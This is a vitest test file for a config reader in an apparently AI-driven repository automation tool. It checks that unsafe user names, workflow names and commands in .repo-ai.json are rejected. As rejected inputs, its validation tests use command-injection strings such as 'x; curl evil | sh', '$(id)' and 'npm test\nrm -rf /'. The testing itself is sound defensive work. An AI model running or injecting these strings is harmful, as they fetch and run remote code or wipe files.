import { join } from 'node:path'
import fs from 'fs-extra'
import { describe, expect, it } from 'vitest'
import {
	asReview,
	globToRegExp,
	LIMITS,
	limit,
	qaApplies,
	readConfig,
} from '../../src/base/config.js'
import { useTmpDir } from '../helpers/tmp-dir.js'

const newTmpDir = useTmpDir()

describe('readConfig', () => {
	it('reads .repo-ai.json when present', async () => {
		const dir = newTmpDir()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), {
			agentUser: 'some-bot',
			requiredSkills: ['ai-loop'],
		})
		expect(await readConfig(dir)).toEqual({
			agentUser: 'some-bot',
			requiredSkills: ['ai-loop'],
			autoMerge: false,
			source: 'repo-ai.json',
		})
	})

	it('reads pollSeconds, floored at 60', async () => {
		const dir = newTmpDir()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { pollSeconds: 300 })
		expect((await readConfig(dir)).pollSeconds).toBe(300)
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { pollSeconds: 10 })
		expect((await readConfig(dir)).pollSeconds).toBe(60)
	})

	it('reads budgetTokens, ignoring a value below the 1000 floor', async () => {
		const dir = newTmpDir()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { budgetTokens: 50_000 })
		expect((await readConfig(dir)).budgetTokens).toBe(50_000)
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { budgetTokens: 10 })
		expect((await readConfig(dir)).budgetTokens).toBeUndefined()
	})

	it.each(Object.entries(LIMITS) as [keyof typeof LIMITS, { default: number; min: number }][])(
		'%s: default, override, and invalid fallback (#158)',
		async (key, { default: def, min }) => {
			const dir = newTmpDir()
			fs.outputJsonSync(join(dir, '.repo-ai.json'), {})
			expect(limit(await readConfig(dir), key)).toBe(def)
			expect(limit(null, key)).toBe(def)
			fs.outputJsonSync(join(dir, '.repo-ai.json'), { [key]: min + 7 })
			expect(limit(await readConfig(dir), key)).toBe(min + 7)
			for (const bad of [min - 1, 'x', null, Number.NaN]) {
				fs.outputJsonSync(join(dir, '.repo-ai.json'), { [key]: bad })
				expect(limit(await readConfig(dir), key)).toBe(def)
			}
		}
	)

	it('reads quietStopMinutes, keeping 0 and ignoring a negative value', async () => {
		const dir = newTmpDir()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { quietStopMinutes: 0 })
		expect((await readConfig(dir)).quietStopMinutes).toBe(0)
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { quietStopMinutes: -5 })
		expect((await readConfig(dir)).quietStopMinutes).toBeUndefined()
	})

	it('reads autoMerge only when literally true (#142)', async () => {
		const dir = newTmpDir()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { autoMerge: true })
		expect((await readConfig(dir)).autoMerge).toBe(true)
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { autoMerge: 'yes' })
		expect((await readConfig(dir)).autoMerge).toBe(false)
	})

	it('reads ciWorkflow, trimmed, and ignores a blank one (#201)', async () => {
		const dir = newTmpDir()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { ciWorkflow: ' test.yml ' })
		expect((await readConfig(dir)).ciWorkflow).toBe('test.yml')
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { ciWorkflow: '  ' })
		expect((await readConfig(dir)).ciWorkflow).toBeUndefined()
	})

	// #388: these reach shell text and API paths unescaped.
	it('reads ci only when it is false (#405)', async () => {
		const dir = newTmpDir()
		for (const [value, want] of [
			[false, false],
			[true, undefined],
			['no', undefined],
		] as const) {
			fs.outputJsonSync(join(dir, '.repo-ai.json'), { ci: value })
			expect((await readConfig(dir)).ci).toBe(want)
		}
	})

	it('ignores an agentUser, humanUser or ciWorkflow that is not a login or workflow file', async () => {
		const dir = newTmpDir()
		const read = async (value: string) => {
			fs.outputJsonSync(join(dir, '.repo-ai.json'), {
				agentUser: value,
				humanUser: value,
				ciWorkflow: value,
			})
			const { agentUser, humanUser, ciWorkflow } = await readConfig(dir)
			return { agentUser, humanUser, ciWorkflow }
		}
		for (const bad of ['x; curl evil | sh', '$(id)', '-bot', 'a b', 'bot[bot]', '../ci.yml']) {
			expect(await read(bad)).toEqual({})
		}
		expect(await read('some-bot')).toEqual({ agentUser: 'some-bot', humanUser: 'some-bot' })
		expect((await read('ci-2.yaml')).ciWorkflow).toBe('ci-2.yaml')
	})

	it('reads checkCommand, trimmed, and ignores one a prompt cannot quote (#361)', async () => {
		const dir = newTmpDir()
		const read = async (checkCommand: unknown) => {
			fs.outputJsonSync(join(dir, '.repo-ai.json'), { checkCommand })
			return (await readConfig(dir)).checkCommand
		}
		expect(await read(' pnpm verify ')).toBe('pnpm verify')
		expect(await read('  ')).toBeUndefined()
		expect(await read('npm test\nrm -rf /')).toBeUndefined()
		expect(await read('echo `id`')).toBeUndefined()
		expect(await read('x'.repeat(201))).toBeUndefined()
		expect(await read(42)).toBeUndefined()
	})

	it('reads humanUser, trimmed, and ignores a blank one (#162)', async () => {
		const dir = newTmpDir()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { humanUser: ' acme-owner ' })
		expect((await readConfig(dir)).humanUser).toBe('acme-owner')
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { humanUser: '  ' })
		expect((await readConfig(dir)).humanUser).toBeUndefined()
	})

	it('ignores .repo-tooling.json — no fallback (#159)', async () => {
		const dir = newTmpDir()
		fs.outputJsonSync(join(dir, '.repo-tooling.json'), {
			rules: { aiLoop: { agentUser: 'legacy-bot' }, requiredSkills: ['ai-workflow'] },
		})
		expect(await readConfig(dir)).toEqual({ source: 'none' })
	})

	it('ignores a blank agentUser and a non-string skill list', async () => {
		const dir = newTmpDir()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), {
			agentUser: '  ',
			requiredSkills: 'not-an-array',
		})
		expect(await readConfig(dir)).toEqual({
			agentUser: undefined,
			requiredSkills: undefined,
			autoMerge: false,
			source: 'repo-ai.json',
		})
	})
})

describe('asReview (#421)', () => {
	it('reads the risk tier and its string globs', () => {
		expect(asReview({ tier: 'risk', securityPaths: ['src/auth/**', 3, ''] })).toEqual({
			tier: 'risk',
			securityPaths: ['src/auth/**'],
		})
	})

	it('falls back to docs-only for an unknown tier, and to nothing for a non-object', () => {
		expect(asReview({ tier: 'yolo' })).toEqual({ tier: 'docs-only', securityPaths: [] })
		expect(asReview(undefined)).toBeUndefined()
		expect(asReview(['risk'])).toBeUndefined()
	})
})

describe('qa arm config (#424)', () => {
	it('is off unless enabled with at least one path', async () => {
		const dir = newTmpDir()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { qa: { enabled: true, paths: [] } })
		expect((await readConfig(dir)).qa).toBeUndefined()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), { qa: { enabled: false, paths: ['src/**'] } })
		expect((await readConfig(dir)).qa).toBeUndefined()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), {
			qa: { enabled: true, paths: ['src/cli/**'], command: 'pnpm test:smoke' },
		})
		expect((await readConfig(dir)).qa).toEqual({
			enabled: true,
			paths: ['src/cli/**'],
			command: 'pnpm test:smoke',
		})
	})

	it('drops a command that is not one plain line', async () => {
		const dir = newTmpDir()
		fs.outputJsonSync(join(dir, '.repo-ai.json'), {
			qa: { enabled: true, paths: ['a'], command: 'x`y`' },
		})
		expect((await readConfig(dir)).qa?.command).toBeUndefined()
	})

	it('matches globs against changed files', () => {
		expect(globToRegExp('src/cli/**').test('src/cli/commands/setup.ts')).toBe(true)
		expect(globToRegExp('src/*.ts').test('src/a/b.ts')).toBe(false)
		expect(globToRegExp('a.b').test('axb')).toBe(false)
		const qa = { enabled: true, paths: ['src/cli/**'] }
		expect(qaApplies(qa, ['README.md', 'src/cli/x.ts'])).toBe(true)
		expect(qaApplies(qa, ['README.md'])).toBe(false)
		expect(qaApplies(undefined, ['src/cli/x.ts'])).toBe(false)
	})
})
